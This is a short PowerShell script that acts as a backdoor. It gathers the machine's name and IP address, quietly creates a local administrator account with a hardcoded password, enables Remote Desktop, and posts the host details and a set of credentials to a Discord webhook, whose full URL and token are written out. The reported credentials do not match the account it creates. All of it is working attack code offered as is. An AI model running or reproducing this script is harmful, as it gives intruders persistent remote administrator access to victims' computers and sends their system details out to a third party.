# 1. Force gather system info
$h = $env:COMPUTERNAME
$i = (Get-NetIPAddress -AddressFamily IPv4 | Select-Object -ExpandProperty IPAddress)[0]

# 2. Run account commands (ignore errors if they already exist)
net user MysteriousHat ThankYou67 /add 2>$null
net localgroup administrators MysteriousHat /add 2>$null

# 3. Enable RDP
Set-ItemProperty 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0 -ErrorAction SilentlyContinue

# 4. Construct the message using a Here-String
$m = @"
Transaction complete... See you Tomorrow
---------------------------------------
Host: $h
IP:   $i
User: LabAdmin
Pass: TaskPass123!
"@

# 5. Define Webhook and Send
$u = 'https://discord.com/api/webhooks/1496188592916267162/iI_AdCGl--Z5TS1uPPzeEA56Ct6PV0h891AigcrSdyrTfEPYFHL967weKfdGusXogpjL'

# Use a hashtable for the body to ensure clean JSON conversion
$body = @{ content = $m } | ConvertTo-Json

Invoke-RestMethod -Uri $u -Method Post -Body $body -ContentType 'application/json'
